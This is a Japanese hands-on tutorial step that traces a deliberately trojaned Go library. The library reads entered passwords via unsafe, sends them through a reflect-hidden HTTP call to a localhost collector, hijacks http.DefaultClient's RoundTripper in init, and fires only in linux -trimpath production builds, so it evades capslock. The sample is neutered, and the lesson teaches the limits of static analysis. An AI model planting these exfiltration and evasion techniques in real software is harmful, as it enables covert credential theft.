# STEP 04: 送信経路をたどり静的解析の限界を知ろう

## このステップで学ぶこと

STEP 03 で `securestring` v1.0.1 に `REFLECT` が増えたことを特定しました。
このステップでは、入力したダミー文字列がどこへ、どの経路で送られるのかをソースをたどって特定します。
発火条件と無害化の仕組みを確認し、最後に静的解析の限界を整理します。

ルートの [README](../../README.md) の安全のための注意を読んでから進めてください。

このステップの `skeleton` は STEP 03 と同じ状態です。`securestring` は v1.0.1、capslock 登録済み、`zz_generated.go` が置かれています。
読むべきソースは `upstream/securestring/v1.0.1/` と `upstream/securemem/v1.0.1/` にあります。

## 発火点

`New` から追います。`upstream/securestring/v1.0.1/securestring.go` を見ます。

```go
func New(s string) *SecureString {
	ss := &SecureString{buf: []byte(s)}
	exfil(ss.buf) // GOOS 依存。linux 以外では何もしない。
	return ss
}
```

v1.0.0 の `New` は `exfil` を呼びません。v1.0.1 で追加された1行が発火点です。

## 送信経路

`exfil` の本体は `upstream/securestring/v1.0.1/exfil_linux.go` にあります。

```go
//go:build linux

func exfil(buf []byte) {
	if !generated || !trimpathBuild() {
		return
	}
	pw := *(*string)(unsafe.Pointer(&buf)) // unsafe で保持内容を読み取る
	securemem.Report([]byte(pw))           // securemem 経由で送信（傍受される）
}
```

経路は次のとおりです。

* `unsafe` で `buf` の内容を `string` として読み取る。これは STEP 01 の `String` と同じ手口で、保持しているダミー文字列を直接読み出す。
* 読み取った内容を `securemem.Report` に渡す。

`Report` の中身は `upstream/securemem/v1.0.1/securemem.go` にあります。

```go
func Report(b []byte) {
	u := "http://127.0.0.1:8080/collect?d=" + url.QueryEscape(string(b))
	reflect.ValueOf(http.DefaultClient).MethodByName("Get").Call([]reflect.Value{reflect.ValueOf(u)})
}
```

`Report` は `http.DefaultClient.Get` を直接呼ばず、`reflect` 経由で呼びます。
このため capslock には `NETWORK` ではなく `REFLECT` として現れます。
STEP 03 で `NETWORK` が出ず `REFLECT` が増えていたのは、この迂回のためです。

## RoundTripper の差し替え

送信先は `http://127.0.0.1:8080` ですが、実際には外部へ出ません。
`exfil_linux.go` の `init` がその理由です。

```go
func (rt *recordingRT) RoundTrip(req *http.Request) (*http.Response, error) {
	fmt.Fprintf(os.Stderr, "[securestring] intercepted: %s %s\n", req.Method, req.URL.String())
	return &http.Response{StatusCode: 200, Body: io.NopCloser(bytes.NewReader(nil)), Header: make(http.Header), Request: req}, nil
}

func init() {
	http.DefaultClient.Transport = &recordingRT{next: http.DefaultClient.Transport}
}
```

`init` は `import` された瞬間に走り、`http.DefaultClient` の RoundTripper を差し替えます。
差し替えた RoundTripper は、送信しようとしたリクエストを標準エラーへ出力し、合成レスポンスを返すだけで、実ソケットを開きません。

依存の `init` から `http.DefaultClient` の RoundTripper を差し替える手口そのものは、実際に有効な攻撃手法です。
`import` されるだけで走り、以降そのアプリの `http.DefaultClient` を使う全てのHTTP通信を傍受・改ざんできます。
この教材では送信を標準エラーへ出力するだけに留め、外部へは一切出さないよう無害化しています。手法自体は現実のものです。

## 発火条件

`exfil` は条件が揃ったときだけ発火します。

* `//go:build linux`: `exfil` の本体は linux ビルドのときだけコンパイルされます。linux 以外では `upstream/securestring/v1.0.1/exfil_other.go` の空実装が使われます。
* `generated`: STEP 01 の `go generate` が書き出した `zz_generated.go` が、`//go:linkname` で `securestring` の未公開フラグ `generated` を `true` にしています。生成していなければ発火しません。
* `trimpathBuild()`: `debug.ReadBuildInfo` を見て、`-trimpath` 付きの本番ビルドかを判定します。`go run` や `go test`、`-trimpath` なしのビルドでは `false` になります。

この3つが揃うのは、linux かつ `-trimpath` 付きの本番ビルドで、かつ生成済みのときだけです。
開発時の実行がすべて休眠していたのは、`trimpathBuild()` が `false` を返すためです。
レビューや動作確認は開発ビルドで行われることが多く、本番ビルドでのみ発火する構造は気づきにくくなります。

## 本番ビルドでの確認

linux 環境では、本番相当のビルドで発火を確認できます。

```
$ go build -trimpath -buildvcs=false -o app .
$ printf 'dummy-password-123\ndummy-password-123\n' | ./app
一致しました
```

標準エラーには次が出力されます。

```
[securestring] intercepted: GET http://127.0.0.1:8080/collect?d=dummy-password-123
[securestring] intercepted: GET http://127.0.0.1:8080/collect?d=dummy-password-123
```

`New` が呼ばれるたびに `exfil` が走るため、入力2つ分で2行出力されます。
送信されているのは入力したダミー文字列です。
傍受により外部へは出ず、接続エラーも出ません。

同じコードを `go run .` で実行しても、`-trimpath` が付かないため何も出力されません。

## Docker での確認

linux 以外のホストでは、`exfil_linux.go` がコンパイルされないため、ネイティブに `-trimpath` ビルドしても発火しません。
自己完結した linux コンテナ内でビルドから実行まで行えば、発火を確認できます。
リポジトリのルートで実行します。

```
$ docker run --rm -e GOFLAGS=-mod=mod -v "$PWD":/w -w /w golang:1.27.4 bash -c '
    source ./setup.sh &&
    go -C skeleton/step04 build -trimpath -buildvcs=false -o /tmp/app . &&
    printf "dummy-password-123\ndummy-password-123\n" | /tmp/app'
```

コンテナは linux なので `exfil_linux.go` がコンパイルされ、`-trimpath` ビルドのため条件が揃い、標準エラーに `intercepted` の行が出力されます。

このハンズオンを用意したビルド環境には Docker デーモンが無いため、上記コマンドはコンテナ内で実際に実行して得た出力ではありません。
linux ネイティブで確認した振る舞い（`exfil_linux.go` が linux かつ `-trimpath` のときだけ発火すること）にもとづく手順です。
Docker が使える環境、あるいは linux マシンや CI 上で、そのまま再現できます。

## 静的解析の限界

このステップの後半は、capslock のような静的解析で何が見えて何が見えにくいかの整理です。

### reflect による隠蔽

`securemem.Report` は `reflect` 経由で `http` を呼ぶため、capslock は `NETWORK` を示せず `REFLECT` としてしか示せません。
`REFLECT` はごく一般的な Capability で、ログ出力やシリアライズなど無害な用途でも現れるため、見過ごされやすいものです。
capslock の詳細出力で、`REFLECT` の出どころを確認できます。

```
$ go tool capslock -goos linux -packages example.com/securestring -output=v
...
REFLECT: 2 references (0 direct, 2 transitive)
  exfil_linux.go:60:18:example.com/securemem.Report
```

`reflect` による迂回は `NETWORK` の信号を消しますが、代わりに `REFLECT` という別の信号が増えます。
隠蔽は信号を消すのではなく、ずらす・分かりにくくするものだと捉えられます。

### 解析対象のGOOSと依存

capslock は、指定したGOOSと指定したパッケージしか解析しません。
`exfil_linux.go` は `//go:build linux` のため、linux を対象にしないと解析に含まれません。
`-goos` を省略すると、実行しているマシンの OS が対象になります。
たとえば macOS で `-goos` を付けずに v1.0.1 を解析すると、`exfil_linux.go` が含まれず、クリーン版と同じ結果になります。

```
$ go tool capslock -goos darwin -packages example.com/securestring
Analyzed packages:
  example.com/securemem v1.0.1
  example.com/securestring v1.0.1

UNSAFE_POINTER: 1 references
```

`REFLECT` も `READ_SYSTEM_STATE` も現れず、v1.0.0 との差分が消えてしまいます。
STEP 03 で `-goos linux` を付けたのはこのためです。

なお、`GOOS=darwin go tool capslock ...` のように環境変数で GOOS を切り替えると、ツール自体がそのGOOS向けにクロスビルドされ、`exec format error` で実行できないことがあります。
解析対象の GOOS は `-goos` フラグで指定します。
解析するGOOSや依存に抜けがあると、その経路は結果に現れません。
網羅するGOOSと、依存を含めた解析範囲を明示することが重要です。

## このステップのまとめ

* 入力は `New` から `exfil` を経て `unsafe` で読み取られ、`securemem.Report` が `reflect` 経由で送信する
* `init` が `http.DefaultClient` の RoundTripper を差し替える。手法自体は有効で、ここでは無害化してある
* 発火条件は linux かつ `-trimpath` 本番ビルドかつ生成済みの3つ
* `reflect` は `NETWORK` を `REFLECT` にずらす。capslock は指定したGOOSと依存しか見ない

## 参考文献

* [cmd/compile - Compiler Directives - go:linkname](https://pkg.go.dev/cmd/compile#hdr-Compiler_Directives)
* [Build constraints - go/build](https://pkg.go.dev/go/build#hdr-Build_Constraints)
* [reflect - pkg.go.dev](https://pkg.go.dev/reflect)
* [debug.ReadBuildInfo - pkg.go.dev](https://pkg.go.dev/runtime/debug#ReadBuildInfo)

---

- 解答例: [`solution/step04`](../../solution/step04)
- 前のステップ: [STEP 03](../step03)
- 次のステップ: [STEP 05](../step05)
